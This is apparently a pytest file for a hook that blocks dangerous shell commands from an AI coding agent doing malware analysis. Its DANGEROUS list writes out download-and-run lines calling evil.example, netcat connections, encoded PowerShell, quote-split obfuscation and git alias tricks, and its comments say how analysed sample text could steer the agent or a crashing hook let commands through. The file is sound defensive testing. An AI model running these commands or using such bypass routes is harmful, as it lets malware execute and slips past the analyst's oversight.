"""Tests for the PreToolUse backstop hook's deny logic.

Loaded by path because the hook lives in the Claude Code adapter (not the python
package) and is intentionally self-contained.
"""

import importlib.util
import io
import json
import re
from pathlib import Path

import pytest

_HOOK = (
    Path(__file__).resolve().parents[1]
    / "adapters" / "claude-code" / "hooks" / "block_dangerous.py"
)
_spec = importlib.util.spec_from_file_location("block_dangerous", _HOOK)
hook = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(hook)


DANGEROUS = [
    "./sample.exe",
    ".\\evil.bin",
    "start malware.exe",
    "powershell -Command Start-Process x.exe",
    "Invoke-Item C:/cases/001/sample/x.bin",
    "iex (something)",
    "curl http://evil.example/payload -o p",
    "wget http://evil.example/p",
    "powershell -enc ZQBjAGgAbwA=",
    "certutil -urlcache -f http://evil.example out",
    "bitsadmin /transfer j http://evil.example out",
    "strings analysis_a1b2.exe_",   # referencing a defanged sample on the host
    "git status\ncmd /c evil.exe",
    "git status\npowershell -Command bad",
    "git log\nstart evil.exe",
    "echo $(powershell -c bad)",
    "ls `powershell bad`",
    # interpreters reached by a path, a subshell, or a shell keyword
    r"C:\Windows\System32\cmd.exe /c calc",
    "/c/Windows/System32/cmd.exe /c calc",
    "C:/Windows/System32/WindowsPowerShell/v1.0/powershell.exe -c x",
    "(cmd /c calc)",
    "{ cmd /c calc; }",
    "if true; then cmd /c calc; fi",
    "env cmd /c calc",
    "echo x | xargs cmd /c",
    r"find . -exec cmd /c calc \;",
    "bash -c 'anything'",
    "sh -c 'anything'",
    'eval "$PAYLOAD"',
    "node -e 'require(1)'",
    "perl -e 'system(1)'",
    'python -c "import subprocess; subprocess.run(1)"',
    "python3 -c 'import urllib.request as u; u.urlopen(1)'",
    'uv run python -c "import socket"',
    # launchers
    "saps calc",
    "ii C:/x.lnk",
    "wmic process call create calc",
    "Invoke-CimMethod -ClassName Win32_Process -MethodName Create",
    "Invoke-WmiMethod -Class Win32_Process -Name Create",
    "Invoke-Command -ScriptBlock { x }",
    "schtasks /create /tn x /tr calc",
    "forfiles /p C:/ /c calc",
    "msiexec /i x.msi",
    "./a.com",
    r".\a.bat",
    "./a.cmd",
    "./a.ps1",
    "./a.vbs",
    "./a.js",
    "./a.msi",
    "./a.jar",
    # network egress
    "nc evil.example 443",
    "ncat evil.example 443",
    "telnet evil.example 23",
    "irm http://evil.example",
    "Invoke-RestMethod http://evil.example",
    "Start-BitsTransfer -Source http://evil.example",
    "(New-Object Net.WebClient).DownloadFile('http://x','y')",
    "(New-Object Net.WebClient).DownloadString('http://x')",
    # quote-split verbs
    "cu''rl http://evil.example",
    'c"m"d /c calc',
    "Start-\"Process\" x",
    # git -c sets an alias, pager or sshCommand: a `!` alias runs any shell command
    "git -c alias.r='!scp a@vm:C:/cases/001/sample/* /tmp/x' r",
    "git -c core.sshCommand=evil fetch",
    "git --config-env=core.pager=X log",
]


@pytest.mark.parametrize("cmd", DANGEROUS)
def test_dangerous_commands_denied(cmd):
    assert hook.evaluate(cmd) is not None


SAFE = [
    "git status",
    "uv run pytest -q",
    "git commit -m 'feat: x'",
    "ls -la cases/",
    "cat cases/001-aaaa/tool-logs/triage_diec_raw.txt",
    "python -m core.runner.mcp_server",
    "grep -r VirtualAlloc cases/001-aaaa/decompilation",
    'python -c "import json; print(json.load(open(1)))"',
    'uv run python -c "print(1)"',
    "uv run python -m core.runner.state",
    "git log --format='%h %s' -5",
    'grep -rn "cmd /c" docs/',
    "find . -name '*.py'",
    "bash scripts/check.sh",
    "ls ./scripts/cmd_notes.txt",
    "echo done && git status",
    "ssh-keygen -l -f key.pub",
    "git push origin main",
    # VM admin from the agent's shell is allowed by the owner's choice; approval prompts guard it
    "ssh -i ~/.ssh/vm_analyst analyst@vm hostname",
    "scp -r core/yara analyst@vm:C:/agent-helpers/yara/",
]


@pytest.mark.parametrize("cmd", SAFE)
def test_safe_commands_allowed(cmd):
    assert hook.evaluate(cmd) is None


def _run_main(monkeypatch, capsys, stdin: str) -> str:
    monkeypatch.setattr("sys.stdin", io.StringIO(stdin))
    assert hook.main() == 0
    return capsys.readouterr().out


def _denied(out: str) -> bool:
    return json.loads(out)["hookSpecificOutput"]["permissionDecision"] == "deny"


@pytest.mark.parametrize("tool", ["Bash", "PowerShell"])
def test_main_denies_a_dangerous_command_from_either_shell_tool(monkeypatch, capsys, tool):
    payload = {"tool_name": tool, "tool_input": {"command": "Start-Process x.exe"}}
    assert _denied(_run_main(monkeypatch, capsys, json.dumps(payload)))


def test_main_allows_a_safe_command(monkeypatch, capsys):
    payload = {"tool_name": "Bash", "tool_input": {"command": "git status"}}
    assert _run_main(monkeypatch, capsys, json.dumps(payload)) == ""


# Claude Code treats a hook that crashes as a non-blocking error and runs the
# command anyway, so every input the hook cannot read has to deny.
UNREADABLE = {
    "not json": "{not json",
    "a list": "[]",
    "tool_input not a dict": '{"tool_input": "x"}',
    "no command": '{"tool_input": {}}',
    "numeric command": '{"tool_input": {"command": 5}}',
}


@pytest.mark.parametrize("stdin", UNREADABLE.values(), ids=UNREADABLE)
def test_main_fails_closed_on_input_it_cannot_read(monkeypatch, capsys, stdin):
    assert _denied(_run_main(monkeypatch, capsys, stdin))


def test_a_list_valued_command_is_denied_not_skipped(monkeypatch, capsys):
    payload = {"tool_input": {"command": ["cmd /c calc"]}}
    assert _denied(_run_main(monkeypatch, capsys, json.dumps(payload)))


def test_the_hook_is_registered_for_both_shell_tools():
    hooks = json.loads((_HOOK.parent / "hooks.json").read_text(encoding="utf-8"))
    matchers = [h["matcher"] for h in hooks["hooks"]["PreToolUse"]]
    for tool in ("Bash", "PowerShell"):
        assert any(re.fullmatch(m, tool) for m in matchers), tool


def test_a_hook_that_cannot_start_blocks_rather_than_passes():
    # Claude Code runs the command when a hook exits non-zero other than 2, and a
    # bare `python` does not exist on stock macOS, so the launch itself must fail closed.
    hooks = json.loads((_HOOK.parent / "hooks.json").read_text(encoding="utf-8"))
    for entry in hooks["hooks"]["PreToolUse"]:
        for h in entry["hooks"]:
            assert h["command"].startswith("uv run --no-project python "), h["command"]
            assert h["command"].endswith("|| exit 2"), h["command"]


def test_no_adapter_auto_approves_any_shell_command():
    # Sample text lands in ./cases/ and can steer the agent: `uv run pytest <case .txt>`
    # runs its `>>>` lines as doctests, and `git log --format=... --output=<path>` writes
    # any file. Every shell command must reach the analyst's prompt.
    root = _HOOK.parents[3]
    settings = json.loads((root / "config" / "settings.example.json").read_text(encoding="utf-8"))
    assert [r for r in settings["permissions"]["allow"] if r.startswith(("Bash(", "PowerShell("))] == []
    oc = json.loads((root / "adapters" / "opencode" / "opencode.json").read_text(encoding="utf-8"))
    assert [p for p, v in oc["permission"]["bash"].items() if v == "allow"] == []
